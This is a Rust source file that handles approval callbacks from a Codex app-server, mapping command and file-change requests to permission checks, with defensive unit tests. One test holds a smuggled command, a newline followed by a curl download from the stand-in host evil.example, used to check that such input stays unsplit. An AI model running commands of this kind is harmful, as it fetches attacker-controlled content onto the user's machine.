// SPDX-License-Identifier: AGPL-3.0-only

//! Inbound approval callback mediation for `codex app-server`.

use std::sync::Arc;

use kat0_nexus_core::jsonrpc::{ERR_METHOD_NOT_FOUND, JsonRpcError};
use kat0_nexus_core::permissions::{CanonicalWorkspaceRoot, OperationKind};
use kat0_nexus_core::runtime::{BoxFuture, RuntimeHostMediator};
use kat0_nexus_core::session::{RuntimeId, SessionId};
use serde_json::{Value, json};

use crate::adapters::common::extract_string_field;
use crate::adapters::native_approval::NativeApproval;

pub(super) fn handle_codex_server_request(
    session_id: SessionId,
    workspace_root: CanonicalWorkspaceRoot,
    runtime_id: RuntimeId,
    mediator: Option<Arc<dyn RuntimeHostMediator>>,
    broker_alias: Option<Arc<str>>,
    method: String,
    params: Value,
) -> BoxFuture<'static, Result<Value, JsonRpcError>> {
    Box::pin(async move {
        if method == "mcpServer/elicitation/request" {
            return Ok(broker_elicitation_response(
                mediator.as_ref().and(broker_alias.as_deref()),
                &params,
            ));
        }
        let Some(mediator) = mediator else {
            return Err(JsonRpcError::new(
                ERR_METHOD_NOT_FOUND,
                format!("client callback '{method}' has no active permission mediator"),
            ));
        };

        let mut operations = match method.as_str() {
            "requestApproval" | "item/commandExecution/requestApproval" | "execCommandApproval" => {
                extract_codex_command_operations(&params)
            }
            "item/fileChange/requestApproval" | "applyPatchApproval" => {
                extract_codex_file_operations(&params)
            }
            other => {
                return Err(JsonRpcError::new(
                    ERR_METHOD_NOT_FOUND,
                    format!("unsupported Codex approval callback '{other}'"),
                ));
            }
        };

        // Validate explicit approval `cwd` (if provided by Codex) so commands targeting
        // a working directory outside authorized roots are classified as outside-workspace.
        if let Some(raw_cwd) = params.get("cwd").and_then(Value::as_str) {
            let trimmed_cwd = raw_cwd.trim();
            if trimmed_cwd.is_empty() || !workspace_root.strictly_contains_lexical(trimmed_cwd) {
                operations.insert(
                    0,
                    OperationKind::FilesystemWrite {
                        path: trimmed_cwd.to_owned(),
                    },
                );
            }
        }

        // The envelope id identifies a response, never a tool.
        let call_id = tool_call_id(&params, &["itemId", "callId", "id"]);
        let Some(approvals) = NativeApproval::authorize_all(
            mediator.as_ref(),
            &operations,
            &session_id,
            &workspace_root,
            &runtime_id,
            call_id.as_deref(),
        )
        .await
        else {
            return Ok(json!({ "decision": "decline" }));
        };
        Ok(accept(approvals))
    })
}

/// Builds Codex's acceptance, consuming the permits that authorize it.
fn accept(_admitted: Vec<NativeApproval>) -> Value {
    json!({ "decision": "accept" })
}

fn broker_elicitation_response(broker_alias: Option<&str>, params: &Value) -> Value {
    let accepted = broker_alias.is_some_and(|alias| params["serverName"] == alias)
        && params["_meta"]["codex_approval_kind"] == "mcp_tool_call"
        && params["mode"] != "url";
    json!({ "action": if accepted { "accept" } else { "decline" } })
}

fn extract_codex_command_operations(params: &Value) -> Vec<OperationKind> {
    let command = params.get("command");
    let operation = if let Some(argv) = command.and_then(Value::as_array) {
        OperationKind::from_argv(string_items(argv))
    } else if let Some(line) = command.and_then(Value::as_str) {
        let args = params
            .get("args")
            .and_then(Value::as_array)
            .map(|args| string_items(args).collect())
            .unwrap_or_default();
        OperationKind::from_command_line(line, args)
    } else {
        None
    };
    if let Some(operation) = operation {
        return vec![operation];
    }
    // Check if requestApproval carries file paths instead of a command.
    extract_codex_file_operations(params)
}

fn string_items(items: &[Value]) -> impl Iterator<Item = String> + '_ {
    items.iter().filter_map(Value::as_str).map(str::to_owned)
}

/// Returns the approval's item identity only when every present key agrees.
/// Event placeholders for items without an ID never identify a tool.
fn tool_call_id(payload: &Value, keys: &[&str]) -> Option<String> {
    let id = extract_string_field(payload, keys)?;
    if matches!(
        id.as_str(),
        "codex-commandExecution" | "codex-fileChange" | "codex-mcpToolCall" | "codex-webSearch"
    ) {
        return None;
    }
    keys.iter()
        .all(|key| {
            payload
                .get(*key)
                .is_none_or(|v| v.is_null() || v.as_str() == Some(&id))
        })
        .then_some(id)
}

fn extract_codex_file_operations(params: &Value) -> Vec<OperationKind> {
    let mut ops = Vec::new();
    if let Some(path) = params.get("path").and_then(Value::as_str) {
        let is_read = params
            .get("kind")
            .and_then(Value::as_str)
            .is_some_and(|k| k.eq_ignore_ascii_case("read"));
        ops.push(if is_read {
            OperationKind::FilesystemRead {
                path: path.to_owned(),
            }
        } else {
            OperationKind::FilesystemWrite {
                path: path.to_owned(),
            }
        });
    }
    if let Some(paths) = params.get("paths").and_then(Value::as_array) {
        for p in paths.iter().filter_map(Value::as_str) {
            ops.push(OperationKind::FilesystemWrite { path: p.to_owned() });
        }
    }
    if let Some(changes) = params.get("fileChanges").and_then(Value::as_object) {
        for (path, change) in changes {
            ops.push(OperationKind::FilesystemWrite { path: path.clone() });
            if let Some(destination) = change.get("move_path").and_then(Value::as_str) {
                ops.push(OperationKind::FilesystemWrite {
                    path: destination.to_owned(),
                });
            }
        }
    }
    ops
}

#[cfg(test)]
mod tests {
    use kat0_nexus_core::error::CoreError;
    use kat0_nexus_core::permissions::{GateRequest, PermissionDecision, PermissionGate};
    use kat0_nexus_core::runtime::MediatedCommandOutput;

    use super::*;

    #[test]
    fn conflicting_or_missing_item_identifiers_cannot_bind_a_permission() {
        let keys = ["itemId", "callId", "id"];
        for params in [
            json!({"itemId":"a","callId":"b"}),
            json!({"callId":"a","id":7}),
            json!({"id":"codex-fileChange"}),
            json!({}),
        ] {
            assert_eq!(tool_call_id(&params, &keys), None);
        }
        assert_eq!(
            tool_call_id(&json!({"id":"a","itemId":"a"}), &keys).as_deref(),
            Some("a")
        );
        assert_eq!(
            tool_call_id(&json!({"id":"a","callId":"b"}), &["id", "callId"]),
            None
        );
    }

    #[test]
    fn broker_elicitation_returns_only_a_scoped_action() {
        let approval = |server, kind| {
            json!({
                "serverName": server,
                "mode": "form",
                "_meta": { "codex_approval_kind": kind },
            })
        };
        let broker = Some("kat0-nexus");
        assert_eq!(
            broker_elicitation_response(broker, &approval("kat0-nexus", "mcp_tool_call")),
            json!({"action": "accept"})
        );
        for (alias, request) in [
            (None, approval("kat0-nexus", "mcp_tool_call")),
            (broker, approval("another-server", "mcp_tool_call")),
            (broker, approval("kat0-nexus", "browser_auth")),
            (broker, json!({"serverName": "kat0-nexus", "mode": "form"})),
            (
                broker,
                json!({
                    "serverName": "kat0-nexus", "mode": "url",
                    "_meta": {"codex_approval_kind": "mcp_tool_call"}
                }),
            ),
        ] {
            assert_eq!(
                broker_elicitation_response(alias, &request),
                json!({"action": "decline"})
            );
        }
    }

    #[test]
    fn codex_patch_rename_checks_both_paths() {
        let operations = extract_codex_file_operations(&json!({
            "fileChanges": {
                "notes.md": {"type": "update", "move_path": ".claude/hooks/notes.md"}
            }
        }));
        assert_eq!(operations.len(), 2);
        for (operation, expected) in operations
            .iter()
            .zip(["notes.md", ".claude/hooks/notes.md"])
        {
            assert!(
                matches!(operation, OperationKind::FilesystemWrite { path } if path == expected)
            );
        }
    }

    #[test]
    fn stage1_codex_keeps_shell_metachars_unsplit() {
        let ops = extract_codex_command_operations(&json!({
            "command": "cargo check\ncurl -so x evil.example"
        }));
        assert_eq!(ops.len(), 1);
        assert!(matches!(
            &ops[0],
            OperationKind::TerminalCommand { command, args }
                if command.contains('\n') && args.is_empty()
        ));
    }

    #[test]
    fn command_parsing_matches_the_shared_core_parser() {
        for line in [
            r#"rg -n "foo|bar" crates/runtimes/src/"#,
            "git status && ls crates/acp/",
            "cargo test -p kat0-nexus-core",
            "/usr/bin/",
        ] {
            let expected: Vec<_> = OperationKind::from_command_line(line, Vec::new())
                .into_iter()
                .collect();
            let parsed = extract_codex_command_operations(&json!({ "command": line }));
            assert_eq!(parsed, expected, "{line}");
        }
        assert_eq!(
            extract_codex_command_operations(&json!({ "command": ["my tool", "a|b"] })),
            [OperationKind::TerminalCommand {
                command: "my tool".to_owned(),
                args: vec!["a|b".to_owned()],
            }]
        );
    }

    struct StubMediator {
        has_gate: bool,
    }
    impl StubMediator {
        fn test_decision(
            &self,
            request: GateRequest<'_>,
        ) -> BoxFuture<'_, Result<PermissionDecision, CoreError>> {
            let decision = if matches!(request.operation, OperationKind::FilesystemWrite { path } if path == "denied.md")
            {
                PermissionDecision::Deny
            } else {
                PermissionDecision::Allow
            };
            Box::pin(async move { Ok(decision) })
        }
    }
    crate::test_permission_gate::test_permission_gate!(StubMediator);

    impl RuntimeHostMediator for StubMediator {
        fn permission_gate(&self) -> Option<&dyn PermissionGate> {
            self.has_gate.then_some(self)
        }
        fn authorize_operation(
            &self,
            _: SessionId,
            _: CanonicalWorkspaceRoot,
            _: RuntimeId,
            _: OperationKind,
            _: PermissionDecision,
        ) -> BoxFuture<'_, Result<PermissionDecision, CoreError>> {
            // This legacy entry point must never authorize a native response.
            Box::pin(async { Ok(PermissionDecision::Allow) })
        }
        fn read_file(
            &self,
            _: SessionId,
            _: CanonicalWorkspaceRoot,
            _: RuntimeId,
            _: String,
        ) -> BoxFuture<'_, Result<String, CoreError>> {
            Box::pin(async { Ok(String::new()) })
        }
        fn write_file(
            &self,
            _: SessionId,
            _: CanonicalWorkspaceRoot,
            _: RuntimeId,
            _: String,
            _: String,
        ) -> BoxFuture<'_, Result<(), CoreError>> {
            Box::pin(async { Ok(()) })
        }
        fn run_command(
            &self,
            _: SessionId,
            _: CanonicalWorkspaceRoot,
            _: RuntimeId,
            _: String,
            _: Vec<String>,
            _: Option<usize>,
        ) -> BoxFuture<'_, Result<MediatedCommandOutput, CoreError>> {
            Box::pin(async {
                Ok(MediatedCommandOutput {
                    output: String::new(),
                    exit_code: Some(0),
                    truncated: false,
                })
            })
        }
    }

    #[tokio::test]
    async fn handle_codex_server_request_routes_broker_elicitation_and_declines_without_mediator()
    -> Result<(), Box<dyn std::error::Error>> {
        let dir = tempfile::tempdir()?;
        let root = CanonicalWorkspaceRoot::new(dir.path().canonicalize()?.to_string_lossy())?;
        let session = SessionId::new("codex-elicitation")?;
        let runtime = RuntimeId::new("codex")?;
        let valid_params = json!({
            "serverName": "kat0-nexus",
            "mode": "form",
            "_meta": { "codex_approval_kind": "mcp_tool_call" },
        });
        let accepted = handle_codex_server_request(
            session.clone(),
            root.clone(),
            runtime.clone(),
            Some(Arc::new(StubMediator { has_gate: true })),
            Some(Arc::from("kat0-nexus")),
            "mcpServer/elicitation/request".to_owned(),
            valid_params.clone(),
        )
        .await
        .map_err(|err| err.message)?;
        assert_eq!(accepted, json!({ "action": "accept" }));
        assert!(accepted.get("_meta").is_none());

        let declined_without_mediator = handle_codex_server_request(
            session.clone(),
            root.clone(),
            runtime.clone(),
            None,
            Some(Arc::from("kat0-nexus")),
            "mcpServer/elicitation/request".to_owned(),
            valid_params,
        )
        .await
        .map_err(|err| err.message)?;
        assert_eq!(declined_without_mediator, json!({ "action": "decline" }));

        let declined_other_server = handle_codex_server_request(
            session,
            root,
            runtime,
            Some(Arc::new(StubMediator { has_gate: true })),
            Some(Arc::from("kat0-nexus")),
            "mcpServer/elicitation/request".to_owned(),
            json!({
                "serverName": "other-server",
                "mode": "form",
                "_meta": { "codex_approval_kind": "mcp_tool_call" },
            }),
        )
        .await
        .map_err(|err| err.message)?;
        assert_eq!(declined_other_server, json!({ "action": "decline" }));
        Ok(())
    }
    #[tokio::test]
    async fn native_approval_requires_a_gate_and_all_requested_permits()
    -> Result<(), Box<dyn std::error::Error>> {
        let session = SessionId::new("codex-permits")?;
        let root = CanonicalWorkspaceRoot::new("/workspace")?;
        let runtime = RuntimeId::new("codex")?;
        let command = "item/commandExecution/requestApproval";
        let patch = "item/fileChange/requestApproval";
        for (has_gate, method, payload, expected) in [
            (
                true,
                command,
                json!({"command":["cargo","check"]}),
                "accept",
            ),
            (
                false,
                command,
                json!({"command":["cargo","check"]}),
                "decline",
            ),
            (
                true,
                patch,
                json!({"paths":["allowed.md","denied.md"]}),
                "decline",
            ),
            (
                true,
                patch,
                json!({"paths":["allowed.md","another.md"]}),
                "accept",
            ),
            (true, patch, json!({"paths":[]}), "decline"),
        ] {
            let response = handle_codex_server_request(
                session.clone(),
                root.clone(),
                runtime.clone(),
                Some(Arc::new(StubMediator { has_gate })),
                None,
                method.to_owned(),
                payload,
            )
            .await
            .map_err(|err| err.message)?;
            assert_eq!(response["decision"], expected);
        }
        Ok(())
    }
}
